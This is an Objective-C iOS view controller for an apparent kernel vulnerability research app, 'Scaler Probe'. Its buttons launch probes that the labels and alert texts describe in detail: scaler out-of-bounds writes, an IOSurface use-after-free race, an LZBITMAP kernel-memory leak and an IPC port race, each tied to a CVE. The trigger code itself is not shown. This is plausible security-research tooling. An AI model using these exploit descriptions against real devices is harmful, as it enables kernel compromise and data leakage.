#import "ViewController.h"
#import "scaler_trigger.h"
#import "uaf_trigger.h"
#import "lzbitmap_probe.h"
#import "ipc_racer.h"

@interface ViewController ()
@property (nonatomic, strong) UILabel *statusLabel;
@property (nonatomic, strong) UILabel *lastCaseLabel;
@property (nonatomic, strong) UIButton *safeButton;
@property (nonatomic, strong) UIButton *targetedButton;
@property (nonatomic, strong) UIButton *tileButton;
@property (nonatomic, strong) UIButton *cropButton;
@property (nonatomic, strong) UIButton *directButton;
@property (nonatomic, strong) UIButton *crossButton;
@property (nonatomic, strong) UIButton *readButton;
@property (nonatomic, strong) UIButton *readAButton;
@property (nonatomic, strong) UIButton *metaButton;
@property (nonatomic, strong) UIButton *exportButton;
@property (nonatomic, strong) UIButton *fullButton;
@property (nonatomic, strong) UIButton *uafCalButton;
@property (nonatomic, strong) UIButton *uafButton;
@property (nonatomic, strong) UIButton *uafDetectButton;
@property (nonatomic, strong) UIButton *openProbeButton;
@property (nonatomic, strong) UIButton *lzButton;
@property (nonatomic, strong) UIButton *ipcButton;
@end

@implementation ViewController

- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor systemBackgroundColor];
    self.title = @"Scaler Probe";

    UILabel *title = [[UILabel alloc] init];
    title.text = @"iOS 27.0.1 AppleM2ScalerCSCDriver probe";
    title.font = [UIFont boldSystemFontOfSize:18];
    title.numberOfLines = 0;
    title.textAlignment = NSTextAlignmentCenter;

    UILabel *note = [[UILabel alloc] init];
    note.text = @"Safe test first. Direct IOKit checks the 420f stride OOB inside plane2. Direct cross removes the absorb plane and checks 8 victim surfaces allocated after the destination. UAF calibrate verifies IOSurfaceRoot selector 17's async contract; the lockdeg test races the notify-registry teardown (public CVE-2026-112477, may panic).\nLZBITMAP leak creates a crafted decmpfs file (CVE-2026-113910) and page-ins it to dump uninitialized kernel pages; fixed in 27.2.\nIPC port-request race targets the ipc_port request table mark/grow/cancel paths (CVE-2026-112507 class, may panic).\nAfter a reboot, check Files > ScalerProbe > last_case.txt, cases.log, uaf.log, lzbitmap.log or ipc.log.";
    note.font = [UIFont systemFontOfSize:13];
    note.textColor = [UIColor secondaryLabelColor];
    note.numberOfLines = 0;
    note.textAlignment = NSTextAlignmentCenter;

    self.statusLabel = [[UILabel alloc] init];
    self.statusLabel.text = @"idle";
    self.statusLabel.font = [UIFont monospacedSystemFontOfSize:13 weight:UIFontWeightRegular];
    self.statusLabel.numberOfLines = 0;
    self.statusLabel.textAlignment = NSTextAlignmentCenter;

    self.lastCaseLabel = [[UILabel alloc] init];
    self.lastCaseLabel.font = [UIFont monospacedSystemFontOfSize:12 weight:UIFontWeightRegular];
    self.lastCaseLabel.numberOfLines = 0;
    self.lastCaseLabel.textAlignment = NSTextAlignmentLeft;

    self.safeButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.safeButton setTitle:@"Run safe test" forState:UIControlStateNormal];
    [self.safeButton addTarget:self action:@selector(runSafe) forControlEvents:UIControlEventTouchUpInside];

    self.targetedButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.targetedButton setTitle:@"Run field sweep (big dest)" forState:UIControlStateNormal];
    [self.targetedButton addTarget:self action:@selector(runTargeted) forControlEvents:UIControlEventTouchUpInside];

    self.tileButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.tileButton setTitle:@"Run tile targeted" forState:UIControlStateNormal];
    [self.tileButton addTarget:self action:@selector(runTileTargeted) forControlEvents:UIControlEventTouchUpInside];

    self.cropButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.cropButton setTitle:@"Run crop 0x100000" forState:UIControlStateNormal];
    [self.cropButton addTarget:self action:@selector(runCrop100000) forControlEvents:UIControlEventTouchUpInside];

    self.directButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.directButton setTitle:@"Run direct IOKit" forState:UIControlStateNormal];
    [self.directButton addTarget:self action:@selector(runDirect) forControlEvents:UIControlEventTouchUpInside];

    self.crossButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.crossButton setTitle:@"Run direct cross-surface" forState:UIControlStateNormal];
    [self.crossButton addTarget:self action:@selector(runCross) forControlEvents:UIControlEventTouchUpInside];

    self.readButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.readButton setTitle:@"Run read/leak matrix" forState:UIControlStateNormal];
    [self.readButton addTarget:self action:@selector(runReadMatrix) forControlEvents:UIControlEventTouchUpInside];

    self.readAButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.readAButton setTitle:@"Run read A (1024 + p3 4096)" forState:UIControlStateNormal];
    [self.readAButton addTarget:self action:@selector(runReadA) forControlEvents:UIControlEventTouchUpInside];

    self.metaButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.metaButton setTitle:@"Run metadata matrix" forState:UIControlStateNormal];
    [self.metaButton addTarget:self action:@selector(runMetadata) forControlEvents:UIControlEventTouchUpInside];

    self.exportButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.exportButton setTitle:@"Export logs" forState:UIControlStateNormal];
    [self.exportButton addTarget:self action:@selector(exportLogs) forControlEvents:UIControlEventTouchUpInside];

    self.fullButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.fullButton setTitle:@"Run full matrix (may panic)" forState:UIControlStateNormal];
    [self.fullButton addTarget:self action:@selector(confirmFull) forControlEvents:UIControlEventTouchUpInside];

    self.uafCalButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.uafCalButton setTitle:@"UAF calibrate (selector 17, no race)" forState:UIControlStateNormal];
    [self.uafCalButton addTarget:self action:@selector(runUafCal) forControlEvents:UIControlEventTouchUpInside];

    self.uafButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.uafButton setTitle:@"Run IOSurface UAF lockdeg (may panic)" forState:UIControlStateNormal];
    [self.uafButton addTarget:self action:@selector(confirmUaf) forControlEvents:UIControlEventTouchUpInside];

    self.uafDetectButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.uafDetectButton setTitle:@"UAF detect (post-close wake port)" forState:UIControlStateNormal];
    [self.uafDetectButton addTarget:self action:@selector(runUafDetect) forControlEvents:UIControlEventTouchUpInside];

    self.openProbeButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.openProbeButton setTitle:@"Kext open probe (AVD/AVE)" forState:UIControlStateNormal];
    [self.openProbeButton addTarget:self action:@selector(runOpenProbe) forControlEvents:UIControlEventTouchUpInside];

    self.lzButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.lzButton setTitle:@"LZBITMAP leak (CVE-2026-113910)" forState:UIControlStateNormal];
    [self.lzButton addTarget:self action:@selector(runLzbitmap) forControlEvents:UIControlEventTouchUpInside];

    self.ipcButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.ipcButton setTitle:@"IPC port-request race (may panic)" forState:UIControlStateNormal];
    [self.ipcButton addTarget:self action:@selector(confirmIpcRace) forControlEvents:UIControlEventTouchUpInside];

    UIStackView *stack = [[UIStackView alloc] initWithArrangedSubviews:
                          @[ title, note, self.statusLabel, self.lzButton, self.ipcButton, self.safeButton, self.targetedButton, self.tileButton, self.cropButton, self.directButton, self.crossButton, self.readButton, self.readAButton, self.metaButton, self.uafCalButton, self.uafButton, self.uafDetectButton, self.openProbeButton, self.exportButton, self.fullButton, self.lastCaseLabel ]];
    stack.axis = UILayoutConstraintAxisVertical;
    stack.spacing = 16;
    stack.translatesAutoresizingMaskIntoConstraints = NO;

    self.navigationItem.rightBarButtonItem =
        [[UIBarButtonItem alloc] initWithTitle:@"Export"
                                         style:UIBarButtonItemStylePlain
                                        target:self
                                        action:@selector(exportLogs)];

    UIScrollView *scroll = [[UIScrollView alloc] initWithFrame:CGRectZero];
    scroll.translatesAutoresizingMaskIntoConstraints = NO;
    scroll.alwaysBounceVertical = YES;
    [self.view addSubview:scroll];
    [scroll addSubview:stack];

    UILayoutGuide *frame = scroll.frameLayoutGuide;
    UILayoutGuide *content = scroll.contentLayoutGuide;
    [NSLayoutConstraint activateConstraints:@[
        [scroll.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor],
        [scroll.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor],
        [scroll.topAnchor constraintEqualToAnchor:self.view.safeAreaLayoutGuide.topAnchor],
        [scroll.bottomAnchor constraintEqualToAnchor:self.view.bottomAnchor],

        [stack.leadingAnchor constraintEqualToAnchor:content.leadingAnchor constant:20],
        [stack.trailingAnchor constraintEqualToAnchor:content.trailingAnchor constant:-20],
        [stack.topAnchor constraintEqualToAnchor:content.topAnchor constant:24],
        [stack.bottomAnchor constraintEqualToAnchor:content.bottomAnchor constant:-24],
        [stack.widthAnchor constraintEqualToAnchor:frame.widthAnchor constant:-40],
    ]];

    [self refreshLastCase];
}

- (void)refreshLastCase {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    NSString *path = [docs.firstObject stringByAppendingPathComponent:@"last_case.txt"];
    NSString *s = [NSString stringWithContentsOfFile:path encoding:NSUTF8StringEncoding error:NULL];
    self.lastCaseLabel.text = s.length ? [@"last case:\n" stringByAppendingString:s] : @"last case: (none)";
}

- (void)runSafe {
    [self runProbe:0];
}

- (void)runTargeted {
    [self runProbe:1];
}

- (void)runTileTargeted {
    [self runProbe:3];
}

- (void)runCrop100000 {
    [self runProbe:4];
}

- (void)runDirect {
    [self runProbe:5];
}

- (void)runCross {
    [self runProbe:6];
}

- (void)runReadMatrix {
    [self runProbe:7];
}

- (void)runReadA {
    [self runProbe:8];
}

- (void)runMetadata {
    [self runProbe:9];
}

- (void)exportLogs {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    NSString *dir = docs.firstObject;
    NSMutableArray *items = [NSMutableArray array];
    for (NSString *name in @[ @"cases.log", @"last_case.txt", @"uaf.log", @"uaf_last.txt", @"lzbitmap.log", @"lzbitmap_last.txt", @"lzbitmap_leak.bin", @"ipc.log", @"ipc_last.txt" ]) {
        NSString *p = [dir stringByAppendingPathComponent:name];
        if ([[NSFileManager defaultManager] fileExistsAtPath:p]) {
            [items addObject:[NSURL fileURLWithPath:p]];
        }
    }
    if (items.count == 0) {
        UIAlertController *a = [UIAlertController alertControllerWithTitle:@"No logs"
                                                                   message:@"cases.log / last_case.txt not found."
                                                            preferredStyle:UIAlertControllerStyleAlert];
        [a addAction:[UIAlertAction actionWithTitle:@"OK" style:UIAlertActionStyleCancel handler:nil]];
        [self presentViewController:a animated:YES completion:nil];
        return;
    }
    UIActivityViewController *vc = [[UIActivityViewController alloc] initWithActivityItems:items
                                                                     applicationActivities:nil];
    if (vc.popoverPresentationController) {
        vc.popoverPresentationController.sourceView = self.view;
        vc.popoverPresentationController.sourceRect = self.view.bounds;
    }
    [self presentViewController:vc animated:YES completion:nil];
}

- (void)confirmFull {
    UIAlertController *alert = [UIAlertController alertControllerWithTitle:@"Full matrix"
                                                                   message:@"This will exercise malformed crop layouts and may panic the device. Continue?"
                                                            preferredStyle:UIAlertControllerStyleAlert];
    [alert addAction:[UIAlertAction actionWithTitle:@"Cancel" style:UIAlertActionStyleCancel handler:nil]];
    [alert addAction:[UIAlertAction actionWithTitle:@"Run" style:UIAlertActionStyleDestructive handler:^(UIAlertAction *a) {
        [self runProbe:2];
    }]];
    [self presentViewController:alert animated:YES completion:nil];
}

- (void)runUafCal {
    [self runUaf:0];
}

- (void)runUafDetect {
    [self runUaf:3];
}

- (void)runOpenProbe {
    [self runUaf:4];
}

- (void)runLzbitmap {
    self.lzButton.enabled = NO;
    self.ipcButton.enabled = NO;
    self.safeButton.enabled = NO;
    self.targetedButton.enabled = NO;
    self.tileButton.enabled = NO;
    self.cropButton.enabled = NO;
    self.directButton.enabled = NO;
    self.crossButton.enabled = NO;
    self.readButton.enabled = NO;
    self.readAButton.enabled = NO;
    self.metaButton.enabled = NO;
    self.fullButton.enabled = NO;
    self.uafCalButton.enabled = NO;
    self.uafButton.enabled = NO;
    self.uafDetectButton.enabled = NO;
    self.openProbeButton.enabled = NO;
    self.statusLabel.text = @"running LZBITMAP leak (64 pages + kernel spray)...";

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        int r = run_lzbitmap_probe(64);
        dispatch_async(dispatch_get_main_queue(), ^{
            self.statusLabel.text = [NSString stringWithFormat:@"run_lzbitmap_probe(64) = %d\nleak: Documents/lzbitmap_leak.bin", r];
            self.safeButton.enabled = YES;
            self.targetedButton.enabled = YES;
            self.tileButton.enabled = YES;
            self.cropButton.enabled = YES;
            self.directButton.enabled = YES;
            self.crossButton.enabled = YES;
            self.readButton.enabled = YES;
            self.readAButton.enabled = YES;
            self.metaButton.enabled = YES;
            self.fullButton.enabled = YES;
            self.uafCalButton.enabled = YES;
            self.uafButton.enabled = YES;
            self.uafDetectButton.enabled = YES;
            self.openProbeButton.enabled = YES;
            self.lzButton.enabled = YES;
            self.ipcButton.enabled = YES;
            [self refreshLastCase];
        });
    });
}

- (void)confirmIpcRace {
    UIAlertController *alert = [UIAlertController alertControllerWithTitle:@"IPC port-request race"
                                                                   message:@"Races the send-possible notification mark path against request-table grow/cancel. This targets the CVE-2026-112507 class (ipc_port request table) and may panic the device. Continue?"
                                                            preferredStyle:UIAlertControllerStyleAlert];
    [alert addAction:[UIAlertAction actionWithTitle:@"Cancel" style:UIAlertActionStyleCancel handler:nil]];
    [alert addAction:[UIAlertAction actionWithTitle:@"Run" style:UIAlertActionStyleDestructive handler:^(UIAlertAction *a) {
        [self runIpcRace];
    }]];
    [self presentViewController:alert animated:YES completion:nil];
}

- (void)runIpcRace {
    NSArray *buttons = @[ self.lzButton, self.ipcButton, self.safeButton, self.targetedButton,
                          self.tileButton, self.cropButton, self.directButton, self.crossButton,
                          self.readButton, self.readAButton, self.metaButton, self.fullButton,
                          self.uafCalButton, self.uafButton, self.uafDetectButton, self.openProbeButton ];
    for (UIButton *b in buttons) b.enabled = NO;
    self.statusLabel.text = @"running IPC port-request race (40s)...";

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        int r = run_ipc_racer(20);
        dispatch_async(dispatch_get_main_queue(), ^{
            self.statusLabel.text = [NSString stringWithFormat:@"run_ipc_racer(20) = %d\nlogs: ipc.log / ipc_last.txt", r];
            for (UIButton *b in buttons) b.enabled = YES;
            [self refreshLastCase];
        });
    });
}

- (void)confirmUaf {
    UIAlertController *alert = [UIAlertController alertControllerWithTitle:@"IOSurface UAF (lockdeg)"
                                                                   message:@"Registers selector 17, hammers IOSurfaceLock/Unlock, then closes the connection to race the notify-registry teardown. This is the public CVE-2026-112477 trigger and may panic the device. Continue?"
                                                            preferredStyle:UIAlertControllerStyleAlert];
    [alert addAction:[UIAlertAction actionWithTitle:@"Cancel" style:UIAlertActionStyleCancel handler:nil]];
    [alert addAction:[UIAlertAction actionWithTitle:@"Run" style:UIAlertActionStyleDestructive handler:^(UIAlertAction *a) {
        [self runUaf:1];
    }]];
    [self presentViewController:alert animated:YES completion:nil];
}

- (void)runUaf:(int)mode {
    self.safeButton.enabled = NO;
    self.targetedButton.enabled = NO;
    self.tileButton.enabled = NO;
    self.cropButton.enabled = NO;
    self.directButton.enabled = NO;
    self.crossButton.enabled = NO;
    self.readButton.enabled = NO;
    self.readAButton.enabled = NO;
    self.metaButton.enabled = NO;
    self.fullButton.enabled = NO;
    self.uafCalButton.enabled = NO;
    self.uafButton.enabled = NO;
    self.uafDetectButton.enabled = NO;
    self.openProbeButton.enabled = NO;
    self.lzButton.enabled = NO;
    self.ipcButton.enabled = NO;
    NSString *uafName = mode == 0 ? @"UAF calibrate"
                       : (mode == 3 ? @"UAF detect (state machine + post-close)"
                       : (mode == 4 ? @"kext open probe (AVD/AVE)" : @"IOSurface UAF lockdeg"));
    self.statusLabel.text = [NSString stringWithFormat:@"running %@...", uafName];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        int r = run_uaf_probe(mode);
        dispatch_async(dispatch_get_main_queue(), ^{
            self.statusLabel.text = [NSString stringWithFormat:@"run_uaf_probe(%d) = %d", mode, r];
            self.safeButton.enabled = YES;
            self.targetedButton.enabled = YES;
            self.tileButton.enabled = YES;
            self.cropButton.enabled = YES;
            self.directButton.enabled = YES;
            self.crossButton.enabled = YES;
            self.readButton.enabled = YES;
            self.readAButton.enabled = YES;
            self.metaButton.enabled = YES;
            self.fullButton.enabled = YES;
            self.uafCalButton.enabled = YES;
            self.uafButton.enabled = YES;
            self.uafDetectButton.enabled = YES;
            self.openProbeButton.enabled = YES;
            self.lzButton.enabled = YES;
            self.ipcButton.enabled = YES;
            [self refreshLastCase];
        });
    });
}

- (void)runProbe:(int)mode {
    self.safeButton.enabled = NO;
    self.targetedButton.enabled = NO;
    self.tileButton.enabled = NO;
    self.cropButton.enabled = NO;
    self.directButton.enabled = NO;
    self.crossButton.enabled = NO;
    self.readButton.enabled = NO;
    self.readAButton.enabled = NO;
    self.metaButton.enabled = NO;
    self.fullButton.enabled = NO;
    self.lzButton.enabled = NO;
    self.ipcButton.enabled = NO;
    NSString *name = mode == 0 ? @"safe test" : (mode == 1 ? @"field sweep" : (mode == 3 ? @"tile targeted" : (mode == 4 ? @"crop 0x100000" : (mode == 5 ? @"direct IOKit" : (mode == 6 ? @"direct cross" : (mode == 7 ? @"read/leak matrix" : (mode == 8 ? @"read A p3" : (mode == 9 ? @"metadata matrix" : @"full matrix"))))))));
    self.statusLabel.text = [NSString stringWithFormat:@"running %@...", name];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        int r = run_scaler_probe(mode);
        dispatch_async(dispatch_get_main_queue(), ^{
            self.statusLabel.text = [NSString stringWithFormat:@"run_scaler_probe(%d) = %d", mode, r];
            self.safeButton.enabled = YES;
            self.targetedButton.enabled = YES;
            self.tileButton.enabled = YES;
            self.cropButton.enabled = YES;
            self.directButton.enabled = YES;
            self.crossButton.enabled = YES;
            self.readButton.enabled = YES;
            self.readAButton.enabled = YES;
            self.metaButton.enabled = YES;
            self.fullButton.enabled = YES;
            self.lzButton.enabled = YES;
            self.ipcButton.enabled = YES;
            [self refreshLastCase];
        });
    });
}

@end
